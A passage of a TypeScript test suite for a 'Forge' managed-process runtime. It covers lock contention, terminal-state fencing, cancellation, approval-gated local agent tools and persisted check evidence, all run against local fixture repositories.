
    writeControlPlaneRecord(fx.controllerHome, {
      namespace: 'process_request_binding',
      scope: fx.repository.repoId,
      key: '000-protected',
      schemaVersion: 1,
      value: {
        schemaVersion: 1,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        requestId: 'protected-request',
        commandFingerprint: 'protected',
        processId: protectedProcessId,
        createdAt: oldCreatedAt,
      },
      expectedRevision: null,
    });
    writeControlPlaneRecord(fx.controllerHome, {
      namespace: 'process_request_binding',
      scope: fx.repository.repoId,
      key: 'fff-stale',
      schemaVersion: 1,
      value: {
        schemaVersion: 1,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        requestId: 'stale-request',
        commandFingerprint: 'stale',
        processId: 'proc_missing_stale_binding',
        createdAt: oldCreatedAt,
      },
      expectedRevision: null,
    });

    expect(
      gcOrphanedProcessRequestBindings(fx.controllerHome, {
        olderThanMs: 7 * 24 * 60 * 60_000,
        maxRows: 1,
      }),
    ).toMatchObject({ examined: 1, removed: 0 });
    expect(
      gcOrphanedProcessRequestBindings(fx.controllerHome, {
        olderThanMs: 7 * 24 * 60 * 60_000,
        maxRows: 1,
      }),
    ).toMatchObject({ examined: 1, removed: 1 });
    expect(
      readControlPlaneRecord(fx.controllerHome, 'process_request_binding', fx.repository.repoId, '000-protected'),
    ).toBeDefined();
    expect(
      readControlPlaneRecord(fx.controllerHome, 'process_request_binding', fx.repository.repoId, 'fff-stale'),
    ).toBeUndefined();
  });

  test('terminal fencing rejects second completion', async () => {
    const fx = fixture();
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.exit(0)'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 5_000,
      timeoutMs: 10_000,
    });
    expect(handle.completed).toBe(true);
    const second = tryCompleteProcessRecord(fx.controllerHome, fx.repository.repoId, handle.processId, 1, {
      status: 'failed',
      exitCode: 99,
    });
    expect(second.ok).toBe(false);
    expect(second.reason).toBe('already_terminal');
  });

  test('Process terminal CAS and regular updates share one exact per-record lock', () => {
    const fx = fixture();
    const processId = 'proc_terminal_shared_cas_fixture';
    const now = new Date().toISOString();
    createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      controllerHome: fx.controllerHome,
      status: 'running',
      route: 'managed',
      command: { kind: 'argv', executable: 'node', args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
      resourceClaims: [],
      interactiveWaitMs: 0,
      timeoutMs: 30_000,
      maxOutputBytes: 1_024,
      startedAt: now,
      updatedAt: now,
      terminalFenceToken: 41,
    });

    const identity = createHash('sha256')
      .update(JSON.stringify([fx.repository.repoId, processId]))
      .digest('hex');
    const lock = { scope: 'global' as const, resource: `process-record-${identity}` };
    withControllerLock(fx.controllerHome, lock, 'competing-process-writer', () => {
      expect(() =>
        tryCompleteProcessRecord(fx.controllerHome, fx.repository.repoId, processId, 41, {
          status: 'succeeded',
          exitCode: 0,
        }),
      ).toThrow('LOCK_HELD');
      expect(() =>
        updateProcessRecord(fx.controllerHome, fx.repository.repoId, processId, { status: 'running_recovered' }),
      ).toThrow('LOCK_HELD');
      expect(() => deleteProcessRecord(fx.controllerHome, fx.repository.repoId, processId)).toThrow('LOCK_HELD');
      expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)?.status).toBe('running');
    });

    const completed = tryCompleteProcessRecord(fx.controllerHome, fx.repository.repoId, processId, 41, {
      status: 'succeeded',
      exitCode: 0,
    });
    expect(completed).toMatchObject({ ok: true, record: { status: 'succeeded', terminalWritten: true } });
    expect(
      tryCompleteProcessRecord(fx.controllerHome, fx.repository.repoId, processId, 41, {
        status: 'failed',
        exitCode: 1,
      }),
    ).toMatchObject({ ok: false, reason: 'already_terminal' });

    // Stale active monitor writes must never revert the terminal outcome.
    const stale = updateProcessRecord(fx.controllerHome, fx.repository.repoId, processId, {
      status: 'running_recovered',
    });
    expect(stale).toMatchObject({ status: 'succeeded', terminalWritten: true, exitCode: 0 });
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)).toMatchObject({
      status: 'succeeded',
      terminalWritten: true,
      exitCode: 0,
    });
  });

  test('independent Process Writer lock contention cannot strand a Runner exit or replay its receipt', async () => {
    const fx = fixture();
    const readyPath = join(fx.root, 'cross-writer-lock-ready');
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        cwd: fx.repoRoot,
        args: [
          '-e',
          [
            'const fs = require("fs");',
            'const started = Date.now();',
            'const timer = setInterval(() => {',
            '  if (fs.existsSync(process.argv[1])) { clearInterval(timer); process.exit(0); }',
            '  if (Date.now() - started > 6000) { clearInterval(timer); process.exit(3); }',
            '}, 20);',
          ].join(' '),
          readyPath,
        ],
      },
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
    });
    expect(handle.completed).toBe(false);
    const identity = createHash('sha256')
      .update(JSON.stringify([fx.repository.repoId, handle.processId]))
      .digest('hex');
    const lock = { scope: 'global' as const, resource: `process-record-${identity}` };
    const code = [
      `import { withControllerLock } from ${JSON.stringify(join(FORGE_ROOT, 'src/effects/controller-locks.ts'))};`,
      'import { writeFileSync } from "fs";',
      `withControllerLock(${JSON.stringify(fx.controllerHome)}, ${JSON.stringify(lock)}, "independent-writer", () => {`,
      `  writeFileSync(${JSON.stringify(readyPath)}, "ready");`,
      '  Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, 1500);',
      '});',
    ].join('\n');
    const competingWriter = spawn(process.execPath, ['-e', code], {
      cwd: FORGE_ROOT,
      stdio: 'ignore',
    });
    try {
      const deadline = Date.now() + 3_000;
      while (!existsSync(readyPath) && Date.now() < deadline && competingWriter.exitCode === null) {
        await new Promise((resolve) => setTimeout(resolve, 15));
      }
      expect(existsSync(readyPath)).toBe(true);

      // The independent Runner exits while another OS process holds its CAS
      // lock. The live waiter must still receive its exact validated receipt.
      const observed = await waitForProcess(fx.controllerHome, fx.repository.repoId, handle.processId, {
        timeoutMs: 4_000,
      });
      expect(observed).toMatchObject({
        processId: handle.processId,
        status: 'succeeded',
        exitCode: 0,
        completed: true,
      });
      expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, handle.processId)?.terminalWritten).not.toBe(
        true,
      );

      await new Promise<void>((resolve) => {
        if (competingWriter.exitCode !== null) return resolve();
        competingWriter.once('exit', () => resolve());
      });
      const recovered = await waitForProcess(fx.controllerHome, fx.repository.repoId, handle.processId, {
        timeoutMs: 4_000,
      });
      expect(recovered).toMatchObject({
        processId: handle.processId,
        status: 'succeeded',
        exitCode: 0,
        completed: true,
      });
      expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, handle.processId)).toMatchObject({
        status: 'succeeded',
        exitCode: 0,
        terminalWritten: true,
      });
    } finally {
      if (competingWriter.exitCode === null) competingWriter.kill();
    }
  });

  test('cancel terminates running process', async () => {
    const fx = fixture();
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setInterval(() => {}, 1000)'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 100,
      timeoutMs: 60_000,
    });
    expect(handle.completed).toBe(false);
    const cancelled = await cancelProcess(fx.controllerHome, fx.repository.repoId, handle.processId);
    expect(cancelled.cancelled === true || cancelled.status === 'cancelled' || cancelled.completed).toBe(true);
  });

  test('cancelProcess yields on transient per-record terminal CAS lock contention instead of failing LOCK_HELD', async () => {
    const fx = fixture();
    const readyPath = join(fx.root, 'cancel-lock-ready');
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setInterval(() => {}, 1000)'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 100,
      timeoutMs: 60_000,
    });
    expect(handle.completed).toBe(false);

    const identity = createHash('sha256')
      .update(JSON.stringify([fx.repository.repoId, handle.processId]))
      .digest('hex');
    const lock = { scope: 'global' as const, resource: `process-record-${identity}` };
    const code = [
      `import { withControllerLock } from ${JSON.stringify(join(FORGE_ROOT, 'src/effects/controller-locks.ts'))};`,
      'import { writeFileSync } from "fs";',
      `withControllerLock(${JSON.stringify(fx.controllerHome)}, ${JSON.stringify(lock)}, "process-terminal-cas", () => {`,
      `  writeFileSync(${JSON.stringify(readyPath)}, "ready");`,
      '  Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, 250);',
      '});',
    ].join('\n');
    const competingWriter = spawn(process.execPath, ['-e', code], {
      cwd: FORGE_ROOT,
      stdio: 'ignore',
    });
    try {
      const deadline = Date.now() + 3_000;
      while (!existsSync(readyPath) && Date.now() < deadline && competingWriter.exitCode === null) {
        await new Promise((resolve) => setTimeout(resolve, 10));
      }
      expect(existsSync(readyPath)).toBe(true);

      const cancelled = await cancelProcess(fx.controllerHome, fx.repository.repoId, handle.processId);
      expect(cancelled).toMatchObject({
        processId: handle.processId,
        completed: true,
        status: 'cancelled',
        cancelled: true,
      });
      await new Promise<void>((resolve) => {
        if (competingWriter.exitCode !== null) return resolve();
        competingWriter.once('exit', () => resolve());
      });
      const finalRecord = getProcessRecord(fx.controllerHome, fx.repository.repoId, handle.processId);
      expect(finalRecord).toMatchObject({
        status: 'cancelled',
        cancelled: true,
        terminalWritten: true,
      });
    } finally {
      if (competingWriter.exitCode === null) competingWriter.kill();
    }
  });

  test('Native Agent resolves lightweight Process receipts without dropping checkout or principal fences', async () => {
    const fx = fixture();
    const checkoutId = fx.repository.activeCheckoutId;
    const process = await startLightweightRepositoryCommand({
      controllerHome: fx.controllerHome,
      repository: fx.repository,
      execution: {
        command: ['git', 'status', '--short'],
        cwd: fx.repoRoot,
        timeoutMs: 10_000,
        maxOutputBytes: 4_096,
      },
      readonlyDirect: true,
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
      principalId: 'forge-desktop-local-harness',
    });
    expect(process.handle.processId.startsWith('lightweight:')).toBe(true);
    // Settle the producing Runtime first; a synchronous child inspection must
    // not block its exit-observation callback and manufacture an unknown outcome.
    const settled = await waitForLightweightProcess(fx.controllerHome, fx.repository.repoId, process.handle.processId, {
      timeoutMs: 5_000,
    });
    expect(settled).toMatchObject({ completed: true, ok: true, exitCode: 0 });

    const script = join(FORGE_ROOT, 'apps/desktop-native/bridge/resources/forge-local-tool.mjs');
    const inspect = (selectedCheckoutId: string) => {
      const child = spawnSync(globalThis.process.execPath, [script], {
        input: JSON.stringify({
          tool: 'process_status',
          repoId: fx.repository.repoId,
          checkoutId: selectedCheckoutId,
          conversationId: 'lightweight-receipt',
          controllerHome: fx.controllerHome,
          sourceRoot: FORGE_ROOT,
          allowEffects: false,
          arguments: { process_id: process.handle.processId, wait_ms: 5_000 },
        }),
        encoding: 'utf8',
        timeout: 12_000,
      });
      expect(child.status, child.stderr).toBe(0);
      return JSON.parse(child.stdout);
    };
    expect(inspect('checkout_foreign')).toEqual({
      ok: false,
      error: 'LOCAL_FORGE_PROCESS_CHECKOUT_MISMATCH',
    });
    const observed = inspect(checkoutId);
    expect(observed).toMatchObject({
      ok: true,
      result: { processId: process.handle.processId, completed: true, status: 'succeeded', exitCode: 0 },
    });
    const foreign = await callProcessTool(
      {
        controllerHome: fx.controllerHome,
        principalId: 'other-principal',
      },
      'process_get',
      {
        repo_id: fx.repository.repoId,
        process_id: process.handle.processId,
      },
    );
    expect(foreign?.isError).toBe(true);
    expect((foreign?.structuredContent?.error as { code?: string } | undefined)?.code).toBe(
      'PROCESS_HANDLE_PRINCIPAL_MISMATCH',
    );
  });

  test('Native Agent local tool cancels a live managed Process through the canonical Process Runtime', async () => {
    const fx = fixture();
    const checkoutId = fx.repository.activeCheckoutId;
    const principalId = 'forge-desktop-local-harness';
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId,
      principalId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setInterval(() => {}, 1000)'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 500,
      timeoutMs: 60_000,
    });
    expect(handle.completed).toBe(false);

    async function runLocalTool(
      tool: 'process_status' | 'process_cancel',
      allowEffects: boolean,
      selectedCheckoutId = checkoutId,
    ) {
      const script = join(FORGE_ROOT, 'apps/desktop-native/bridge/resources/forge-local-tool.mjs');
      const child = spawn(process.execPath, [script], { stdio: ['pipe', 'pipe', 'pipe'] });
      let stdout = '';
      let stderr = '';
      child.stdout.setEncoding('utf8');
      child.stderr.setEncoding('utf8');
      child.stdout.on('data', (chunk: string) => {
        stdout += chunk;
      });
      child.stderr.on('data', (chunk: string) => {
        stderr += chunk;
      });
      const exitCode = await new Promise<number>((resolve, reject) => {
        child.once('error', reject);
        child.once('close', (code) => resolve(code ?? -1));
        child.stdin.end(
          JSON.stringify({
            tool,
            repoId: fx.repository.repoId,
            checkoutId: selectedCheckoutId,
            conversationId: 'native-agent-process-cancel-test',
            controllerHome: fx.controllerHome,
            sourceRoot: FORGE_ROOT,
            allowEffects,
            arguments: { process_id: handle.processId },
          }),
        );
      });
      if (exitCode !== 0) throw new Error(`Native Agent local tool exited ${exitCode}: ${stderr}`);
      return JSON.parse(stdout) as { ok: boolean; error?: string; result?: Record<string, unknown> };
    }

    try {
      const before = await runLocalTool('process_status', false);
      expect(before).toMatchObject({
        ok: true,
        result: { processId: handle.processId, completed: false, status: 'running' },
      });
      expect(await runLocalTool('process_cancel', false)).toEqual({
        ok: false,
        error: 'LOCAL_FORGE_TOOL_REQUIRES_USER_APPROVAL',
      });
      const afterDenied = await runLocalTool('process_status', false);
      expect(afterDenied).toMatchObject({
        ok: true,
        result: { processId: handle.processId, completed: false, status: 'running' },
      });
      expect(await runLocalTool('process_cancel', true, 'checkout_other')).toEqual({
        ok: false,
        error: 'LOCAL_FORGE_PROCESS_CHECKOUT_MISMATCH',
      });
      const afterWrongCheckout = await runLocalTool('process_status', false);
      expect(afterWrongCheckout).toMatchObject({
        ok: true,
        result: { processId: handle.processId, completed: false, status: 'running' },
      });
      const cancelled = await runLocalTool('process_cancel', true);
      expect(cancelled).toMatchObject({
        ok: true,
        result: { processId: handle.processId, completed: true, status: 'cancelled', cancelled: true },
      });
      const after = await runLocalTool('process_status', false);
      expect(after).toMatchObject({
        ok: true,
        result: { processId: handle.processId, completed: true, status: 'cancelled', cancelled: true },
      });
    } finally {
      const terminal = getProcessHandle(fx.controllerHome, fx.repository.repoId, handle.processId);
      if (terminal?.completed !== true) {
        await cancelProcess(fx.controllerHome, fx.repository.repoId, handle.processId);
      }
    }
  });

  test('Runner exit receipt terminalizes before an inherited descendant closes Runner stdio', async () => {
    const fx = fixture();
    const runnerEntry = join(fx.root, 'delayed-close-runner.mjs');
    const descendantPidPath = join(fx.root, 'runner-descendant.pid');
    const previousRunnerEntry = process.env.FORGE_PROCESS_RUNNER_ENTRY;
    writeFileSync(
      runnerEntry,
      [
        "import { readFileSync, writeFileSync } from 'node:fs';",
        "import { spawn } from 'node:child_process';",
        "const descriptorPath = process.argv[process.argv.indexOf('--descriptor') + 1];",
        "const descriptor = JSON.parse(readFileSync(descriptorPath, 'utf8'));",
        'writeFileSync(descriptor.exitReceiptPath, JSON.stringify({ schemaVersion: 1, processId: descriptor.processId, exitCode: 65, finishedAt: new Date().toISOString(), startedAt: descriptor.startedAt, stdoutBytes: 0, stderrBytes: 0, stdoutStoredBytes: 0, stderrStoredBytes: 0, logTruncated: false, runnerPid: process.pid, commandExecutedOnce: true }));',
        `const descendant = spawn(process.execPath, ['-e', 'setTimeout(() => process.exit(0), 5000)'], { detached: true, stdio: 'inherit' });`,
        `writeFileSync(${JSON.stringify(descendantPidPath)}, String(descendant.pid));`,
        'descendant.unref();',
        'process.exit(1);',
      ].join('\n'),
    );
    process.env.FORGE_PROCESS_RUNNER_ENTRY = runnerEntry;

    try {
      const handle = await spawnManagedProcess({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        executionIdentity: executionIdentityForRepository(fx.repository),
        command: { kind: 'argv', executable: 'node', args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
        interactiveWaitMs: 0,
        timeoutMs: 10_000,
        returnHandleImmediately: true,
      });
      process.env.FORGE_PROCESS_RUNNER_ENTRY = previousRunnerEntry ?? '';
      const observedAt = Date.now();
      const terminal = await waitForProcess(fx.controllerHome, fx.repository.repoId, handle.processId, {
        timeoutMs: 1_000,
      });
      expect(Date.now() - observedAt).toBeLessThan(1_000);
      expect(terminal).toMatchObject({ processId: handle.processId, status: 'failed', completed: true, exitCode: 65 });
      expect(processRuntimeResourceDiagnostics().activeProcessIds).not.toContain(handle.processId);
    } finally {
      if (process.env.FORGE_PROCESS_RUNNER_ENTRY === runnerEntry)
        process.env.FORGE_PROCESS_RUNNER_ENTRY = previousRunnerEntry ?? '';
      if (existsSync(descendantPidPath)) {
        const pid = Number(readFileSync(descendantPidPath, 'utf8'));
        if (Number.isInteger(pid) && pid > 0) {
          try {
            process.kill(pid, 'SIGTERM');
          } catch {
            /* descendant may have exited */
          }
        }
      }
    }
  });

  test('controller cancellation owns terminalization when Runner exits without a receipt', async () => {
    const fx = fixture();
    const runnerEntry = join(fx.root, 'no-receipt-runner.mjs');
    const previous = process.env.FORGE_PROCESS_RUNNER_ENTRY;
    writeFileSync(
      runnerEntry,
      "import { spawn } from 'node:child_process'; spawn(process.execPath, ['-e', 'setInterval(() => {}, 1000)'], { stdio: 'inherit' }); setInterval(() => {}, 1000);",
    );
    process.env.FORGE_PROCESS_RUNNER_ENTRY = runnerEntry;
    let processId: string | undefined;
    try {
      const handle = await spawnManagedProcess({
        controllerHome: fx.controllerHome,
        repoId: fx.repository.repoId,
        checkoutId: fx.repository.activeCheckoutId,
        executionIdentity: executionIdentityForRepository(fx.repository),
        command: { kind: 'argv', executable: 'node', args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
        interactiveWaitMs: 0,
        timeoutMs: 60_000,
        returnHandleImmediately: true,
      });
      process.env.FORGE_PROCESS_RUNNER_ENTRY = previous ?? '';
      processId = handle.processId;
      const cancelled = await cancelProcess(fx.controllerHome, fx.repository.repoId, processId);
      expect(cancelled).toMatchObject({ processId, status: 'cancelled', completed: true, cancelled: true });
      expect(processRuntimeResourceDiagnostics().activeProcessIds).not.toContain(processId);
    } finally {
      if (process.env.FORGE_PROCESS_RUNNER_ENTRY === runnerEntry)
        process.env.FORGE_PROCESS_RUNNER_ENTRY = previous ?? '';
      if (processId && getProcessHandle(fx.controllerHome, fx.repository.repoId, processId)?.completed !== true)
        await cancelProcess(fx.controllerHome, fx.repository.repoId, processId);
    }
  });

  test('restart attach preserves a recovered runner success after monitor drop', async () => {
    const fx = fixture();
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 250)'],
        cwd: fx.repoRoot,
      },
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
      returnHandleImmediately: true,
    });
    expect(handle.completed).toBe(false);
    __resetLiveMonitorsForTests();
    const recovery = recoverManagedProcesses(fx.controllerHome, fx.repository.repoId);
    expect(
      recovery.recovered.includes(handle.processId) || recovery.completedFromReceipt.includes(handle.processId),
    ).toBe(true);
    const completed = await waitForProcess(fx.controllerHome, fx.repository.repoId, handle.processId, {
      timeoutMs: 5_000,
    });
    expect(completed).toMatchObject({ completed: true, ok: true, status: 'succeeded', exitCode: 0 });
  });
});

describe('run_check Process Runtime facade', () => {
  test('semantic scope is physical Check scope, not consumer or transport identity', () => {
    const checkoutScope = persistedCheckSemanticScopeKey({ checkoutId: 'checkout-a' }, 'checkout');
    expect(checkoutScope).toBe('checkout:checkout-a');
    expect(
      persistedCheckSemanticScopeKey(
        { checkoutId: 'checkout-a', verificationBinding: { executionSessionId: 'session-a' } },
        'checkout',
      ),
    ).toBe(checkoutScope);
    expect(
      persistedCheckSemanticScopeKey(
        { checkoutId: 'checkout-a', verificationBinding: { issueId: 'ISS-b', taskId: 'T2' } },
        'checkout',
      ),
    ).toBe(checkoutScope);
    expect(persistedCheckSemanticScopeKey({ checkoutId: 'checkout-b' }, 'checkout')).not.toBe(checkoutScope);
    expect(persistedCheckSemanticScopeKey({ checkoutId: 'checkout-a' }, 'repository')).toBe('repository');
  });
  test('reuses identical Check Process evidence across generic consumers', async () => {
    const fx = fixture();
    const common = {
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      repoRoot: fx.repoRoot,
      executionIdentity: executionIdentityForRepository(fx.repository),
      checkId: 'quick-ok',
      interactiveWaitMs: 5_000,
    };
    const first = await runPersistedCheckViaProcessRuntime({
      ...common,
      requestId: 'consumer-check-a',
      commandId: 'consumer-check-a',
      verificationBinding: { issueId: 'ISS-a', taskId: 'T1' },
    });
    const second = await runPersistedCheckViaProcessRuntime({
      ...common,
      requestId: 'consumer-check-b',
      commandId: 'consumer-check-b',
      verificationBinding: { issueId: 'ISS-b', taskId: 'T2' },
    });
    expect(first.process?.completed).toBe(true);
    expect(second.process?.completed).toBe(true);
    expect(second.process?.processId).toBe(first.process?.processId);
    expect(second.process?.semanticDeduplicated).toBe(true);
  });
  test('structured check failure remains acceptance failure evidence', async () => {
    const fx = fixture();
    const result = await runPersistedCheckViaProcessRuntime({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      repoRoot: fx.repoRoot,
      executionIdentity: executionIdentityForRepository(fx.repository),
      checkId: 'quick-fail',
      requestId: 'quick-fail-acceptance',
      commandId: 'quick-fail-acceptance',
      verificationBinding: { executionSessionId: 'session-quick-fail' },
      interactiveWaitMs: 5_000,
    });
    expect(result.process).toMatchObject({ completed: true, ok: false, status: 'failed' });
    const record = getProcessRecord(fx.controllerHome, fx.repository.repoId, result.process!.processId);
    expect(record).toBeDefined();
    expect(classifyPersistedCheckTerminalEvidence(record!, 'quick-fail')).toMatchObject({
      state: 'matched',
      failureClass: 'acceptance_failure',
    });
  });

  test('preserves governed-test file evidence through the persisted Check receipt', async () => {
    const fx = fixture();
    const checksPath = join(fx.repoRoot, '.forge', 'checks.json');
    const checks = JSON.parse(readFileSync(checksPath, 'utf8')) as { version: number; checks: Record<string, unknown> };
    const evidence = {
      schemaVersion: 1,
      producer: 'test-governance',
      gate: 'full',
      status: 'failed',
      failures: 1,
      failureClasses: ['infrastructure'],
      failureDetails: [
        {
          file: 'tests/failure-contract.test.ts',
          failureClass: 'infrastructure',
          failureCode: 'TEST_INFRA_FILE_WALL_TIMEOUT',
          attempts: 2,
          durationMs: 25,
        },
      ],
      failureDetailsTruncated: false,
      contaminated: false,
    };
    const encodedEvidence = JSON.stringify(evidence);
    checks.checks['package:test:full'] = {
      description: 'structured governed-test failure',
      command: [
        'node',
        '-e',
        `const fs=require('fs');const p=process.env.FORGE_CHECK_STRUCTURED_RESULT_PATH;if(!p)throw new Error('missing structured result path');fs.writeFileSync(p,${JSON.stringify(encodedEvidence)});process.exit(1)`,
      ],
      timeoutMs: 30_000,
    };
    writeFileSync(checksPath, JSON.stringify(checks, null, 2));
    spawnSync('git', ['-C', fx.repoRoot, 'add', '.forge/checks.json'], { encoding: 'utf8' });
    spawnSync('git', ['-C', fx.repoRoot, 'commit', '-m', 'add structured governed check'], { encoding: 'utf8' });

    const result = await runPersistedCheckViaProcessRuntime({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      repoRoot: fx.repoRoot,
      executionIdentity: executionIdentityForRepository(fx.repository),
      checkId: 'package:test:full',
      requestId: 'structured-governed-fail',
      commandId: 'structured-governed-fail',
      verificationBinding: { executionSessionId: 'session-structured-governed-fail' },
      interactiveWaitMs: 5_000,
    });
    expect(result.process).toMatchObject({ completed: true, ok: false, status: 'failed' });
    const record = getProcessRecord(fx.controllerHome, fx.repository.repoId, result.process!.processId);
    expect(record).toBeDefined();
    expect(classifyPersistedCheckTerminalEvidence(record!, 'package:test:full')).toMatchObject({
      state: 'matched',
      failureClass: 'infrastructure_failure',
      failureEvidence: {
        gate: 'full',
        failureClasses: ['infrastructure'],
        failureDetails: [
          { file: 'tests/failure-contract.test.ts', failureCode: 'TEST_INFRA_FILE_WALL_TIMEOUT', attempts: 2 },
        ],
      },
    });
  });

  test('keeps a post-receipt signal as infrastructure failure instead of source acceptance', async () => {
    const fx = fixture();
    const checksPath = join(fx.repoRoot, '.forge', 'checks.json');
    const checks = JSON.parse(readFileSync(checksPath, 'utf8')) as { version: number; checks: Record<string, unknown> };
    const evidence = {
      schemaVersion: 1,
      producer: 'test-governance',
      gate: 'full',
      status: 'failed',
      failures: 1,
      failureClasses: ['source'],
      failureDetails: [
        {
          file: 'tests/failure-contract.test.ts',
          failureClass: 'source',
          failureCode: 'TEST_SOURCE_ASSERTION_FAILED',
          attempts: 1,
          durationMs: 1,
        },
      ],
      failureDetailsTruncated: false,
      contaminated: false,
    };
    const encodedEvidence = JSON.stringify(evidence);
    checks.checks['package:test:full'] = {
      description: 'structured source failure followed by signal',
      command: [
        'sh',
        '-c',
        `node -e ${JSON.stringify(`const fs=require('fs');const p=process.env.FORGE_CHECK_STRUCTURED_RESULT_PATH;if(!p)throw new Error('missing structured result path');fs.writeFileSync(p,${JSON.stringify(encodedEvidence)})`)}; kill -TERM $$`,
      ],
      timeoutMs: 30_000,
    };
    writeFileSync(checksPath, JSON.stringify(checks, null, 2));
    spawnSync('git', ['-C', fx.repoRoot, 'add', '.forge/checks.json'], { encoding: 'utf8' });
    spawnSync('git', ['-C', fx.repoRoot, 'commit', '-m', 'add signalled structured check'], { encoding: 'utf8' });

    const result = await runPersistedCheckViaProcessRuntime({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      repoRoot: fx.repoRoot,
      executionIdentity: executionIdentityForRepository(fx.repository),
      checkId: 'package:test:full',
      requestId: 'structured-signal-fail',
      commandId: 'structured-signal-fail',
      verificationBinding: { executionSessionId: 'session-structured-signal-fail' },
      interactiveWaitMs: 5_000,
    });
    expect(result.process).toMatchObject({ completed: true, ok: false, status: 'failed' });
    const record = getProcessRecord(fx.controllerHome, fx.repository.repoId, result.process!.processId);
    expect(record).toBeDefined();
    expect(classifyPersistedCheckTerminalEvidence(record!, 'package:test:full')).toMatchObject({
      state: 'matched',
      failureClass: 'infrastructure_failure',
      failureEvidence: {
        gate: 'full',
        failureClasses: ['source'],
        failureDetails: [{ file: 'tests/failure-contract.test.ts', failureCode: 'TEST_SOURCE_ASSERTION_FAILED' }],
      },
    });
  });

  test('short check completes without ExecutionJob path', async () => {
    const fx = fixture();
    const result = await runCheckViaProcessRuntime({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      repoRoot: fx.repoRoot,
      checkId: 'quick-ok',
      interactiveWaitMs: 5_000,
      executionIdentity: executionIdentityForRepository(fx.repository),
    });
    expect(result.mode).toBe('direct');
    expect(result.ok).toBe(true);
    expect(result.durableSideEffects.executionJobCount).toBe(0);
    expect(result.durableSideEffects.localJobCount).toBe(0);
    expect(result.durableSideEffects.workerSpawnCount).toBe(0);
  });

  test('lightweight process joins the authoritative child exit when post-execution fingerprint evidence times out', async () => {
    const fx = fixture();
    writeFileSync(
      join(fx.repoRoot, 'write-three.mjs'),
      [
        "await Bun.write('terminal-a.txt', 'a\\n');",
        "await Bun.write('terminal-b.txt', 'b\\n');",
        "await Bun.write('terminal-c.txt', 'c\\n');",
      ].join('\n'),
    );
    spawnSync('git', ['-C', fx.repoRoot, 'add', 'write-three.mjs'], { encoding: 'utf8' });
    spawnSync('git', ['-C', fx.repoRoot, 'commit', '-m', 'add terminal timeout fixture'], { encoding: 'utf8' });

    let completedEvidence: { evidenceError?: { code: string; message: string } } | undefined;
    const started = await startLightweightRepositoryCommand({
      controllerHome: fx.controllerHome,
      repository: fx.repository,
      execution: {
        command: [process.execPath, 'write-three.mjs'],
        mutationPaths: ['terminal-a.txt', 'terminal-b.txt', 'terminal-c.txt'],
        snapshotFingerprintTimeoutMs: 1,
      },
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
      commandId: 'post-snapshot-timeout-terminal',
      onCompleted: (result) => {
        completedEvidence = result;
      },
    });
    expect(started.handle.processId).toStartWith('lightweight:');

    const terminal = await waitForLightweightProcess(
      fx.controllerHome,
      fx.repository.repoId,
      started.handle.processId,
      { timeoutMs: 2_000 },
    );
    expect(terminal).toMatchObject({ completed: true, status: 'succeeded', ok: true, exitCode: 0 });
    const recovered = getLightweightProcessHandle(fx.controllerHome, fx.repository.repoId, started.handle.processId);
    expect(recovered).toMatchObject({ completed: true, status: 'succeeded', ok: true, exitCode: 0 });

    for (let attempt = 0; attempt < 40 && completedEvidence === undefined; attempt += 1) {
      await new Promise((resolve) => setTimeout(resolve, 10));
    }
    expect(completedEvidence?.evidenceError?.code).toBe('SNAPSHOT_WORKER_TIMEOUT');
  });

